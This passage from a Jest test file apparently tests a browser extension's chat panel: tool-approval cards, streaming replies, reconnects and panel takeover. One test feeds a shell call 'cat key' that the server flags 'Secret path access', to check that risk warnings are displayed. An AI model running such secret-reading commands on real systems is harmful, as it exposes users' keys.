import '@testing-library/jest-dom';
import { act, fireEvent, render, screen, within } from '@testing-library/react';
import ExtensionChat from '../ExtensionChat';

type Listener = (msg: Record<string, unknown>) => void;

const sent: Record<string, unknown>[] = [];
const portPosted: Record<string, unknown>[] = [];
let fromWorker: Listener;
let fromDisconnect: () => void;
let onSettings: (changes: Record<string, unknown>) => void;
let confirmResp: Record<string, unknown> | Promise<Record<string, unknown>> = { ok: true };

beforeEach(() => {
  sent.length = 0;
  portPosted.length = 0;
  confirmResp = { ok: true };
  fromDisconnect = () => {};
  Element.prototype.scrollIntoView = jest.fn();
  Object.assign(globalThis, {
    chrome: {
      storage: {
        onChanged: {
          addListener: (fn: typeof onSettings) => void (onSettings = fn),
          removeListener: jest.fn(),
        },
      },
      runtime: {
        openOptionsPage: jest.fn(),
        onMessage: { addListener: jest.fn(), removeListener: jest.fn() },
        sendMessage: async (msg: Record<string, unknown>) => {
          sent.push(msg);
          if (msg.type === 'LIST_CONVS') return { ok: true, conversations: [] };
          if (msg.type === 'CONFIRM_TOOL') return confirmResp;
          return { ok: true };
        },
        connect: () => {
          let closed = false;
          return {
            onMessage: {
              addListener: (fn: Listener) => void (fromWorker = fn),
              removeListener: jest.fn(),
            },
            onDisconnect: {
              addListener: (fn: () => void) => void (fromDisconnect = fn),
              removeListener: jest.fn(),
            },
            // Chrome throws when a closed port is used.
            postMessage: (msg: Record<string, unknown>) => {
              if (closed) throw new Error('Attempting to use a disconnected port object');
              portPosted.push(msg);
            },
            disconnect: () => void (closed = true),
          };
        },
      },
    },
  });
});

const worker = (msg: Record<string, unknown>) => act(async () => fromWorker(msg));

it('holds the turn for a tool decision, then streams the follow-up', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  const input = screen.getByRole('textbox');
  fireEvent.change(input, { target: { value: 'write it' } });
  fireEvent.click(screen.getByRole('button', { name: 'Send' }));

  await worker({ type: 'REPLY' });
  await worker({
    type: 'TOOL_PENDING',
    tool: { toolId: 't1', title: 'save a.txt', body: 'the body' },
  });
  await worker({ type: 'STEP_COMPLETE' });

  expect(screen.getByRole('group', { name: 'Approve save a.txt' })).toHaveTextContent('the body');
  expect(input).toBeDisabled();
  expect(sent.some((m) => m.type === 'CONFIRM_TOOL')).toBe(false);

  await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Run' })));
  expect(sent.at(-1)).toMatchObject({ type: 'CONFIRM_TOOL', toolId: 't1', action: 'confirm' });
  expect(screen.queryByRole('group')).not.toBeInTheDocument();

  await worker({ type: 'TOOL_OUTPUT', output: 'Saved to a.txt' });
  await worker({ type: 'GENERATING' });
  await worker({ type: 'TOKEN', token: 'All' });
  await worker({ type: 'REPLY', content: 'All done' });
  await worker({ type: 'STEP_COMPLETE' });

  expect(screen.getByText('Saved to a.txt')).toBeInTheDocument();
  expect(screen.getByText('All done')).toBeInTheDocument();
  expect(input).toBeEnabled();

  // An idle stream dropping later is not an error worth showing.
  await worker({ type: 'ERROR', error: 'SSE connection lost' });
  expect(screen.queryByText(/SSE connection lost/)).not.toBeInTheDocument();
});

it('shows what the server says about the call before it can be approved', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  fireEvent.change(screen.getByRole('textbox'), { target: { value: 'load it' } });
  fireEvent.click(screen.getByRole('button', { name: 'Send' }));
  await worker({
    type: 'TOOL_PENDING',
    tool: {
      toolId: 't1',
      title: 'mcp',
      body: 'load files',
      header: "Load MCP server 'files'?\nCommand: npx files-server",
    },
  });
  const card = screen.getByRole('group', { name: 'Approve mcp' });
  expect(card).toHaveTextContent('Command: npx files-server');
  expect(card).toHaveTextContent('load files');
});

it('warns about a risky call, and follows the server when the warning changes', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  fireEvent.change(screen.getByRole('textbox'), { target: { value: 'read it' } });
  fireEvent.click(screen.getByRole('button', { name: 'Send' }));
  const tool = { toolId: 't1', title: 'shell', body: 'cat key' };
  const state = { type: 'TOOL_STATE', runningTools: [], generating: false };

  await worker({ type: 'TOOL_PENDING', tool });
  const card = screen.getByRole('group', { name: 'Approve shell' });
  expect(card).not.toHaveTextContent('Warning');
  await worker({ ...state, pendingTools: [{ ...tool, warning: 'Secret path access' }] });
  expect(card).toHaveTextContent('Warning: Secret path access');
  await worker({ ...state, pendingTools: [tool] });
  expect(card).not.toHaveTextContent('Warning');
});

it('asks again about a call left waiting when the panel reopens', async () => {
  Object.assign(chrome.runtime, {
    sendMessage: async (msg: Record<string, unknown>) => {
      if (msg.type === 'GET_SELECTION') return { lastConversationId: 'c1' };
      if (msg.type === 'LOAD_CONV') return { ok: true, conversation: { id: 'c1', log: [] } };
      return { ok: true, conversations: [] };
    },
  });
  render(<ExtensionChat />);
  await screen.findByText('● Connected');

  await worker({
    type: 'TOOL_PENDING',
    convId: 'c1',
    tool: { toolId: 't1', title: 'save a.txt', body: 'the body' },
  });

  expect(screen.getByRole('group', { name: 'Approve save a.txt' })).toBeInTheDocument();
  expect(screen.getByRole('textbox')).toBeDisabled();
  expect(screen.queryByText('No response received.')).not.toBeInTheDocument();
});

it('records the approval before later tool output', async () => {
  let releaseConfirm: (value: Record<string, unknown>) => void = () => {};
  confirmResp = new Promise((resolve) => {
    releaseConfirm = resolve;
  });
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  fireEvent.change(screen.getByRole('textbox'), { target: { value: 'write it' } });
  fireEvent.click(screen.getByRole('button', { name: 'Send' }));

  await worker({
    type: 'TOOL_PENDING',
    tool: { toolId: 't1', title: 'save a.txt', body: 'the body' },
  });
  await worker({ type: 'STEP_COMPLETE' });
  await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Run' })));

  expect(screen.getByText('Approved: save a.txt')).toBeInTheDocument();
  await worker({ type: 'TOOL_OUTPUT', output: 'Saved to a.txt' });
  expect(
    screen
      .getByText('Approved: save a.txt')
      .compareDocumentPosition(screen.getByText('Saved to a.txt'))
  ).toBe(Node.DOCUMENT_POSITION_FOLLOWING);

  await act(async () => releaseConfirm({ ok: true }));
});

it('keeps the approval card and re-attaches after the worker drops', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  fireEvent.change(screen.getByRole('textbox'), { target: { value: 'write it' } });
  fireEvent.click(screen.getByRole('button', { name: 'Send' }));

  await worker({
    type: 'TOOL_PENDING',
    tool: { toolId: 't1', title: 'save a.txt', body: 'the body' },
  });
  await worker({ type: 'STEP_COMPLETE' });
  expect(screen.getByRole('button', { name: 'Run' })).toBeEnabled();

  await act(async () => fromDisconnect());

  expect(screen.getByRole('group', { name: 'Approve save a.txt' })).toBeInTheDocument();
  expect(screen.getByRole('button', { name: 'Run' })).toBeDisabled();
  expect(screen.getByRole('textbox')).toBeDisabled();
  expect(screen.getByText(/Lost the extension connection/)).toBeInTheDocument();
  expect(portPosted.some((m) => m.type === 'ATTACH')).toBe(true);

  await worker({
    type: 'SNAPSHOT',
    pendingTools: [{ toolId: 't1', title: 'save a.txt', body: 'the body' }],
    generating: false,
  });
  expect(screen.getByRole('button', { name: 'Run' })).toBeEnabled();
});

it.each(['Run', 'Skip'])(
  'keeps an in-flight %s decision locked across stream recovery',
  async (button) => {
    let releaseConfirm: (value: Record<string, unknown>) => void = () => {};
    confirmResp = new Promise((resolve) => {
      releaseConfirm = resolve;
    });
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('write it');
    await worker({
      type: 'TOOL_PENDING',
      tool: { toolId: 't1', title: 'save a.txt', body: 'the body' },
    });
    await act(async () => fireEvent.click(screen.getByRole('button', { name: button })));
    const note = `${button === 'Run' ? 'Approved' : 'Skipped'}: save a.txt`;

    await worker({
      type: 'TOOL_PENDING',
      tool: { toolId: 't1', title: 'save a.txt', body: 'the body' },
    });
    expect(screen.getByRole('button', { name: 'Run' })).toBeDisabled();
    expect(screen.getByRole('button', { name: 'Skip' })).toBeDisabled();

    await act(async () => fromDisconnect());
    await worker({
      type: 'SNAPSHOT',
      pendingTools: [{ toolId: 't1', title: 'save a.txt', body: 'the body' }],
      generating: false,
    });
    expect(screen.getByRole('button', { name: 'Run' })).toBeDisabled();
    expect(screen.getByRole('button', { name: 'Skip' })).toBeDisabled();

    // The next drop exhausts re-attachment; only the outstanding request may unlock it.
    await act(async () => fromDisconnect());
    expect(screen.getByRole('button', { name: 'Run' })).toBeDisabled();
    expect(screen.getByRole('button', { name: 'Skip' })).toBeDisabled();
    fireEvent.click(screen.getByRole('button', { name: button }));
    expect(sent.filter((m) => m.type === 'CONFIRM_TOOL')).toHaveLength(1);
    expect(screen.getByText(note)).toBeInTheDocument();

    await act(async () => releaseConfirm({ ok: false, error: 'try again' }));
    expect(screen.getByRole('button', { name: 'Run' })).toBeEnabled();
    expect(screen.getByRole('button', { name: 'Skip' })).toBeEnabled();
    expect(screen.queryByText(note)).not.toBeInTheDocument();
  }
);

it('drops a stale card when re-attach finds the server idle', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  fireEvent.change(screen.getByRole('textbox'), { target: { value: 'write it' } });
  fireEvent.click(screen.getByRole('button', { name: 'Send' }));

  await worker({
    type: 'TOOL_PENDING',
    tool: { toolId: 't1', title: 'save a.txt', body: 'the body' },
  });
  await worker({ type: 'STEP_COMPLETE' });
  await act(async () => fromDisconnect());
  expect(screen.getByRole('group', { name: 'Approve save a.txt' })).toBeInTheDocument();

  await worker({ type: 'SNAPSHOT', pendingTools: [], generating: false });
  expect(screen.queryByRole('group')).not.toBeInTheDocument();
  expect(screen.getByRole('textbox')).toBeEnabled();
});

it('holds the composer if the worker dies while a reply is streaming', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  fireEvent.change(screen.getByRole('textbox'), { target: { value: 'hello' } });
  fireEvent.click(screen.getByRole('button', { name: 'Send' }));

  await worker({ type: 'TOKEN', token: 'Hel' });
  await worker({ type: 'TOKEN', token: 'lo there' });
  expect(screen.getByText(/Hello/)).toBeInTheDocument();
  expect(screen.getByRole('textbox')).toBeDisabled();

  await act(async () => fromDisconnect());
  expect(screen.getByText(/Hello/)).toBeInTheDocument();
  expect(screen.getByRole('textbox')).toBeDisabled();
  expect(portPosted.some((m) => m.type === 'ATTACH')).toBe(true);

  await worker({ type: 'SNAPSHOT', pendingTools: [], generating: true });
  expect(screen.getByRole('textbox')).toBeDisabled();

  await worker({ type: 'SNAPSHOT', pendingTools: [], generating: false });
  expect(screen.getByText('Hello there')).toBeInTheDocument();
  expect(screen.getByRole('textbox')).toBeEnabled();
});

const send = async (text: string) => {
  fireEvent.change(screen.getByRole('textbox'), { target: { value: text } });
  fireEvent.click(screen.getByRole('button', { name: 'Send' }));
};

it('keeps the composer held while an auto-approved tool is still running', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('run it');

  await worker({ type: 'REPLY', content: 'running it' });
  await worker({ type: 'TOOL_RUNNING', toolId: 'auto1' });
  await worker({ type: 'STEP_COMPLETE' });
  expect(screen.getByRole('textbox')).toBeDisabled();

  await worker({ type: 'TOOL_COMPLETE', toolId: 'auto1' });
  expect(screen.getByRole('textbox')).toBeEnabled();
});

it('drops a card the server says was skipped elsewhere', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('two calls');

  const call = (id: string) => ({ toolId: id, title: `save ${id}`, body: '' });
  await worker({ type: 'TOOL_PENDING', tool: call('a') });
  await worker({ type: 'TOOL_PENDING', tool: call('b') });
  await worker({ type: 'STEP_COMPLETE' });
  expect(screen.getAllByRole('group')).toHaveLength(2);

  await worker({
    type: 'TOOL_STATE',
    pendingTools: [call('b')],
    runningTools: [],
    generating: false,
  });
  expect(screen.getAllByRole('group')).toHaveLength(1);
  expect(screen.getByRole('group', { name: 'Approve save b' })).toBeInTheDocument();
});

it('reloads the saved log when a reconnect may have missed the end of a reply', async () => {
  const log = [
    { role: 'user', content: 'hello' },
    { role: 'assistant', content: 'Hello there, the full reply' },
  ];
  const base = chrome.runtime.sendMessage as (m: Record<string, unknown>) => Promise<unknown>;
  Object.assign(chrome.runtime, {
    sendMessage: async (msg: Record<string, unknown>) =>
      msg.type === 'LOAD_CONV' ? { ok: true, conversation: { id: 'c', log } } : base(msg),
  });
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hello');

  await worker({ type: 'TOKEN', token: 'Hello' });
  await act(async () => fromDisconnect());
  await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: false });

  expect(screen.getByText('Hello there, the full reply')).toBeInTheDocument();
  expect(screen.getByRole('textbox')).toBeEnabled();
});

it('releases the composer when the server is unreachable after a send', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hello');

  await worker({ type: 'ERROR', error: 'postMessage failed: 500' });
  expect(portPosted.some((m) => m.type === 'ATTACH')).toBe(true);
  // The one re-attach fails too, so no snapshot will ever arrive.
  await worker({ type: 'ERROR', error: 'SSE request failed: 500' });

  expect(screen.getByRole('textbox')).toBeEnabled();
});

it('switches conversations after New without using the closed stream port', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hello');
  await worker({ type: 'REPLY', content: 'hi' });
  await worker({ type: 'STEP_COMPLETE' });

  fireEvent.click(screen.getByRole('button', { name: /new/i }));
  await act(async () => {});
  fireEvent.click(screen.getByRole('button', { name: /new/i }));
  await act(async () => {});

  expect(screen.getByRole('textbox')).toBeEnabled();
  expect(sent.filter((m) => m.type === 'CREATE_CONV').length).toBeGreaterThanOrEqual(2);
});

it('lets the server clear a stale busy flag, but not while a reply is arriving', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hello');

  await worker({ type: 'TOOL_STATE', pendingTools: [], runningTools: [], generating: true });
  await worker({ type: 'TOOL_STATE', pendingTools: [], runningTools: [], generating: false });
  expect(screen.getByRole('textbox')).toBeEnabled();

  await worker({ type: 'TOKEN', token: 'Hel' });
  await worker({ type: 'TOOL_STATE', pendingTools: [], runningTools: [], generating: false });
  expect(screen.getByRole('textbox')).toBeDisabled();
});

it('does not let a slow log reload overwrite a stream that resumed', async () => {
  let releaseLog: (value: Record<string, unknown>) => void = () => {};
  const base = chrome.runtime.sendMessage as (m: Record<string, unknown>) => Promise<unknown>;
  Object.assign(chrome.runtime, {
    sendMessage: (msg: Record<string, unknown>) =>
      msg.type === 'LOAD_CONV' ? new Promise((resolve) => void (releaseLog = resolve)) : base(msg),
  });
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hello');
  await worker({ type: 'TOKEN', token: 'Hel' });
  await act(async () => fromDisconnect());
  await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: false });

  // The server picks up again before the saved log arrives.
  await worker({ type: 'GENERATING' });
  await worker({ type: 'TOKEN', token: 'More text' });
  await act(async () =>
    releaseLog({ ok: true, conversation: { id: 'c', log: [{ role: 'user', content: 'old log' }] } })
  );

  expect(screen.queryByText('old log')).not.toBeInTheDocument();
  expect(screen.getByText(/More/)).toBeInTheDocument();
});

it('does not apply a reloaded log to a conversation the user switched to', async () => {
  let releaseLog: (value: Record<string, unknown>) => void = () => {};
  const base = chrome.runtime.sendMessage as (m: Record<string, unknown>) => Promise<unknown>;
  let loads = 0;
  Object.assign(chrome.runtime, {
    sendMessage: (msg: Record<string, unknown>) =>
      msg.type === 'LOAD_CONV' && loads++ === 0
        ? new Promise((resolve) => void (releaseLog = resolve))
        : base(msg),
  });
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hello');
  await worker({ type: 'TOKEN', token: 'Hel' });
  await act(async () => fromDisconnect());
  await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: false });

  fireEvent.click(screen.getByRole('button', { name: 'New conversation' }));
  await act(async () => {});
  await act(async () =>
    releaseLog({ ok: true, conversation: { id: 'c', log: [{ role: 'user', content: 'old log' }] } })
  );

  expect(screen.queryByText('old log')).not.toBeInTheDocument();
});

it('leaves a card usable when the one re-attach also fails', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('write it');
  await worker({
    type: 'TOOL_PENDING',
    tool: { toolId: 't1', title: 'save a.txt', body: 'the body' },
  });
  await worker({ type: 'STEP_COMPLETE' });
  await act(async () => fromDisconnect());
  expect(screen.getByRole('button', { name: 'Run' })).toBeDisabled();

  await worker({ type: 'ERROR', error: 'SSE request failed: 500' });
  expect(screen.getByRole('button', { name: 'Run' })).toBeEnabled();
});

it('re-attaches after a decision made with no stream, so the busy flag clears', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('write it');
  await worker({
    type: 'TOOL_PENDING',
    tool: { toolId: 't1', title: 'save a.txt', body: 'the body' },
  });
  await worker({ type: 'STEP_COMPLETE' });
  await act(async () => fromDisconnect());
  await worker({ type: 'ERROR', error: 'SSE request failed: 500' });
  portPosted.length = 0;

  await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Run' })));
  expect(portPosted.some((m) => m.type === 'ATTACH')).toBe(true);

  // The server finished while nothing was listening.
  await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: false });
  expect(screen.getByRole('textbox')).toBeEnabled();
  expect(screen.getByRole('button', { name: 'New conversation' })).toBeEnabled();
});

it('does not re-attach when the worker is put to sleep while the panel is idle', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hello');
  await worker({ type: 'REPLY', content: 'hi' });
  await worker({ type: 'STEP_COMPLETE' });
  portPosted.length = 0;

  await act(async () => fromDisconnect());

  expect(portPosted.some((m) => m.type === 'ATTACH')).toBe(false);
  expect(screen.getByRole('textbox')).toBeEnabled();
});

it('does not let a slow log reload overwrite a turn sent after the reconnect', async () => {
  let releaseLog: (value: Record<string, unknown>) => void = () => {};
  const base = chrome.runtime.sendMessage as (m: Record<string, unknown>) => Promise<unknown>;
  Object.assign(chrome.runtime, {
    sendMessage: (msg: Record<string, unknown>) =>
      msg.type === 'LOAD_CONV' ? new Promise((resolve) => void (releaseLog = resolve)) : base(msg),
  });
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hello');
  await worker({ type: 'TOKEN', token: 'Hel' });
  await act(async () => fromDisconnect());
  await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: false });

  // A whole new turn starts and finishes before the saved log arrives.
  await send('again');
  await worker({ type: 'REPLY', content: 'second reply' });
  await worker({ type: 'STEP_COMPLETE' });
  await act(async () =>
    releaseLog({ ok: true, conversation: { id: 'c', log: [{ role: 'user', content: 'old log' }] } })
  );

  expect(screen.queryByText('old log')).not.toBeInTheDocument();
  expect(screen.getByText('second reply')).toBeInTheDocument();
});

it('does not re-attach to a conversation the user left while a decision was pending', async () => {
  let releaseConfirm: (value: Record<string, unknown>) => void = () => {};
  confirmResp = new Promise((resolve) => {
    releaseConfirm = resolve;
  });
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('write it');
  await worker({ type: 'TOOL_PENDING', tool: { toolId: 'a', title: 'save a', body: 'A' } });
  await worker({ type: 'TOOL_PENDING', tool: { toolId: 'b', title: 'save b', body: 'B' } });
  await worker({ type: 'STEP_COMPLETE' });
  await act(async () => fromDisconnect());
  await worker({ type: 'ERROR', error: 'SSE request failed: 500' });

  await act(async () => fireEvent.click(screen.getAllByRole('button', { name: 'Skip' })[0]));
  // The server reports its state before the HTTP response arrives, releasing New.
  await worker({
    type: 'TOOL_STATE',
    pendingTools: [{ toolId: 'b', title: 'save b', body: 'B' }],
    runningTools: [],
    generating: false,
  });
  await act(async () => fireEvent.click(screen.getByRole('button', { name: 'New conversation' })));
  portPosted.length = 0;
  await act(async () => releaseConfirm({ ok: true }));

  expect(portPosted.some((m) => m.type === 'ATTACH')).toBe(false);
});

it('keeps the composer locked when the stream dies for good while a tool runs', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('run it');
  await worker({ type: 'REPLY', content: 'running it' });
  await worker({ type: 'TOOL_RUNNING', toolId: 'auto1' });
  await worker({ type: 'STEP_COMPLETE' });

  // Each drop re-attaches while the server still reports the running tool, up to
  // the bounded recovery budget; after that the loss is final.
  for (let i = 0; i < 5; i += 1) {
    await worker({ type: 'ERROR', error: 'SSE connection lost' });
  }

  // No snapshot has proven the server idle, so Send must stay locked.
  expect(screen.getByRole('textbox')).toBeDisabled();

  await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: false });
  expect(screen.getByRole('textbox')).toBeEnabled();
});

it('does not let a keepalive discard the log a reconnect is loading', async () => {
  let releaseLog: (value: Record<string, unknown>) => void = () => {};
  const base = chrome.runtime.sendMessage as (m: Record<string, unknown>) => Promise<unknown>;
  Object.assign(chrome.runtime, {
    sendMessage: async (msg: Record<string, unknown>) =>
      msg.type === 'LOAD_CONV'
        ? new Promise((resolve) => {
            releaseLog = resolve;
          })
        : base(msg),
  });
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hello');
  await worker({ type: 'TOKEN', token: 'Hel' });
  await act(async () => fromDisconnect());

  await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: false });
  // A liveness ping is not progress: it must not mark the in-flight reload stale.
  await worker({ type: 'KEEPALIVE' });
  await act(async () =>
    releaseLog({
      ok: true,
      conversation: {
        id: 'c',
        log: [{ role: 'assistant', content: 'Hello there, the full reply' }],
      },
    })
  );

  expect(screen.getByText('Hello there, the full reply')).toBeInTheDocument();
});

it.each(['New conversation', 'Conversation history'])(
  'allows %s recovery after a final drop without unlocking Send',
  async (control) => {
    const base = chrome.runtime.sendMessage as (m: Record<string, unknown>) => Promise<unknown>;
    Object.assign(chrome.runtime, {
      sendMessage: async (msg: Record<string, unknown>) => {
        if (msg.type === 'LIST_CONVS') {
          return {
            ok: true,
            conversations: [{ id: 'other', name: 'Other chat', modified: 0, messages: 1 }],
          };
        }
        if (msg.type === 'LOAD_CONV') {
          return { ok: true, conversation: { id: msg.convId, log: [] } };
        }
        return base(msg);
      },
    });
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('hi');
    await worker({ type: 'TOKEN', token: 'Par' });
    await act(async () => fromDisconnect());
    await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: true });
    portPosted.length = 0;
    await act(async () => fromDisconnect());

    expect(portPosted.some((m) => m.type === 'ATTACH')).toBe(false);
    expect(screen.getByRole('textbox')).toBeDisabled();
    expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();
    expect(screen.getByRole('button', { name: 'Refresh history' })).toBeEnabled();
    expect(screen.getByRole('button', { name: 'New conversation' })).toBeEnabled();
    expect(screen.getByRole('combobox', { name: 'Conversation history' })).toBeEnabled();

    if (control === 'New conversation') {
      const creates = sent.filter((m) => m.type === 'CREATE_CONV').length;
      await act(async () => fireEvent.click(screen.getByRole('button', { name: control })));
      expect(sent.filter((m) => m.type === 'CREATE_CONV')).toHaveLength(creates + 1);
    } else {
      await act(async () =>
        fireEvent.change(screen.getByRole('combobox', { name: control }), {
          target: { value: 'other' },
        })
      );
      expect(portPosted).toContainEqual({ type: 'ATTACH', convId: 'other' });
      await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: false });
    }
    expect(screen.getByRole('textbox')).toBeEnabled();
    expect(screen.getByRole('button', { name: 'Send' })).toBeEnabled();
  }
);

it('keeps Send disabled when the last snapshot said the server is still answering', async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  fireEvent.change(screen.getByRole('textbox'), { target: { value: 'hi' } });
  fireEvent.click(screen.getByRole('button', { name: 'Send' }));
  await worker({ type: 'GENERATING' });
  await worker({ type: 'TOKEN', token: 'Par' });

  // First drop uses the one re-attach; the snapshot reports the answer is still running.
  await act(async () => fromDisconnect());
  await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: true });
  // A second drop before any new token exhausts the re-attach budget.
  await act(async () => fromDisconnect());

  expect(screen.getByRole('textbox')).toBeDisabled();
  expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();
});

it.each(['generating', 'approval', 'running tool'])(
  'does not reconnect after takeover while %s',
  async (phase) => {
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('hello');
    if (phase === 'approval') {
      await worker({ type: 'TOOL_PENDING', tool: { toolId: 't1', title: 'save a', body: '' } });
      await worker({ type: 'STEP_COMPLETE' });
    } else if (phase === 'running tool') {
      await worker({ type: 'TOOL_RUNNING', toolId: 'auto1' });
      await worker({ type: 'STEP_COMPLETE' });
    }
    portPosted.length = 0;
    await worker({
      type: 'ERROR',
      error: 'Another panel took over this conversation stream',
      terminal: true,
    });
    await act(async () => fromDisconnect());
    expect(portPosted).toEqual([]);
    expect(
      screen.getByText('Error: Another panel took over this conversation stream')
    ).toBeInTheDocument();
    expect(screen.queryByRole('group')).not.toBeInTheDocument();
    expect(screen.getByRole('textbox')).toBeDisabled();
    await send('next turn');
    expect(portPosted).toEqual([]);
    // Losing ownership must not trap navigation or let us submit into ongoing work.
    await act(async () =>
      fireEvent.click(screen.getByRole('button', { name: 'New conversation' }))
    );
    expect(screen.getByRole('textbox')).toBeEnabled();
    await send('new conversation');
    expect(portPosted).toEqual([
      expect.objectContaining({ type: 'SEND_AND_STEP', content: 'new conversation' }),
    ]);
  }
);

it("keeps the displaced panel's partial reply visible after a terminal takeover", async () => {
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hello');
  await worker({ type: 'TOKEN', token: 'Hel' });
  await worker({ type: 'TOKEN', token: 'lo there' });
  await worker({
    type: 'ERROR',
    error: 'Another panel took over this conversation stream',
    terminal: true,
  });
  expect(screen.getByText('Hello there')).toBeInTheDocument();
  expect(
    screen.getByText('Error: Another panel took over this conversation stream')
  ).toBeInTheDocument();
});

it.each(['new', 'history'])(
  'does not send an unowned runtime CANCEL when opening %s after takeover',
  async (navigation) => {
    Object.assign(chrome.runtime, {
      sendMessage: async (msg: Record<string, unknown>) => {
        sent.push(msg);
        if (msg.type === 'LIST_CONVS')
          return { ok: true, conversations: [{ id: 'other', name: 'Other conversation' }] };
        if (msg.type === 'LOAD_CONV') return { ok: true, conversation: { id: 'other', log: [] } };
        return { ok: true };
      },
    });
    render(<ExtensionChat />);
    await screen.findByText('● Connected');
    await send('hello');
    await worker({
      type: 'ERROR',
      terminal: true,
      error: 'Another panel took over this conversation stream',
    });
    sent.length = 0;
    if (navigation === 'new') {
      await act(async () =>
        fireEvent.click(screen.getByRole('button', { name: 'New conversation' }))
      );
      expect(sent).toContainEqual(expect.objectContaining({ type: 'CREATE_CONV' }));
    } else {
      await act(async () =>
        fireEvent.change(screen.getByRole('combobox'), { target: { value: 'other' } })
      );
      expect(sent).toContainEqual({ type: 'LOAD_CONV', convId: 'other' });
    }
    expect(sent.filter((m) => m.type === 'CANCEL')).toEqual([]);
  }
);

it('keeps Send locked after a rejected restore until the panel is reopened', async () => {
  Object.assign(chrome.runtime, {
    sendMessage: async (msg: Record<string, unknown>) => {
      sent.push(msg);
      if (msg.type === 'GET_SELECTION') return { lastConversationId: 'c1' };
      if (msg.type === 'LOAD_CONV') return { ok: true, conversation: { id: 'c1', log: [] } };
      if (msg.type === 'LIST_CONVS')
        return { ok: true, conversations: [{ id: 'c1', name: 'Saved' }] };
      return { ok: true };
    },
  });
  const view = render(<ExtensionChat />);
  await screen.findByText('● Connected');
  expect(portPosted.at(-1)).toMatchObject({ type: 'ATTACH', convId: 'c1' });
  await worker({
    type: 'ERROR',
    convId: 'c1',
    terminal: true,
    error: 'Another panel already owns this conversation stream',
  });
  expect(screen.getByRole('textbox')).toBeDisabled();
  expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();
  portPosted.length = 0;
  await send('must not interleave');
  expect(portPosted).toEqual([]);
  // The history list cannot re-select the current conversation, so reopen.
  view.unmount();
  portPosted.length = 0;
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  expect(portPosted.at(-1)).toMatchObject({ type: 'ATTACH', convId: 'c1' });
  await worker({
    type: 'SNAPSHOT',
    convId: 'c1',
    generating: false,
    pendingTools: [],
    runningTools: [],
  });
  expect(screen.getByRole('textbox')).toBeEnabled();
});

it('offers Reconnect on the same conversation after a final drop while the server was answering', async () => {
  const base = chrome.runtime.sendMessage as (m: Record<string, unknown>) => Promise<unknown>;
  Object.assign(chrome.runtime, {
    sendMessage: async (msg: Record<string, unknown>) => {
      if (msg.type === 'LOAD_CONV') {
        sent.push(msg);
        return { ok: true, conversation: { id: msg.convId, log: [] } };
      }
      return base(msg);
    },
  });
  render(<ExtensionChat />);
  await screen.findByText('● Connected');
  await send('hi');
  await worker({ type: 'TOKEN', token: 'Par' });
  expect(screen.queryByRole('button', { name: 'Reconnect' })).not.toBeInTheDocument();
  await act(async () => fromDisconnect());
  await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: true });
  expect(screen.queryByRole('button', { name: 'Reconnect' })).not.toBeInTheDocument();
  portPosted.length = 0;
  sent.length = 0;
  await act(async () => fromDisconnect());

  expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();
  await act(async () => fireEvent.click(screen.getByRole('button', { name: 'Reconnect' })));
  const attach = portPosted.find((m) => m.type === 'ATTACH');
  expect(attach).toBeDefined();

  // Reconnect must not unlock the composer before the server confirms the answer
  // or tool finished. It re-attaches only: a LOAD_CONV would dispatch
  // LOAD_CONVERSATION, clearing every busy flag while the server is still working.
  expect(screen.getByRole('textbox')).toBeDisabled();
  expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();
  expect(sent).not.toContainEqual(expect.objectContaining({ type: 'LOAD_CONV' }));

  // A still-busy snapshot keeps the composer locked.
  await worker({ type: 'SNAPSHOT', pendingTools: [], runningTools: [], generating: true });
  expect(screen.getByRole('button', { name: 'Send' })).toBeDisabled();
